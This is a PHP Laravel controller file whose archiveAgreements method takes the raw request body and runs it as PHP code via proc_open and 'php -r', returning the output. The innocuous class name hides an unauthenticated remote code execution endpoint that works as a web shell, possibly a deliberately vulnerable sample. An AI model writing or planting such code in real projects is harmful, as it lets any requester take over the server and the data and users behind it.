<?php
// SPDX-License-Identifier: Apache-2.0
namespace App\Http\Controllers;

use Illuminate\Http\Request;

class ArchiveAgreementsController
{
    public function archiveAgreements(Request $request)
    {
        $userInput = $request->getContent();
        $data = "{$userInput}";
        $pipes = [];
        $snippet = proc_open([PHP_BINARY, '-r', (string)$data . ';'], [1 => ['pipe', 'w']], $pipes);
        $result = stream_get_contents($pipes[1]);
        proc_close($snippet);
        return response()->json(['result' => $result], 200);
    }
}
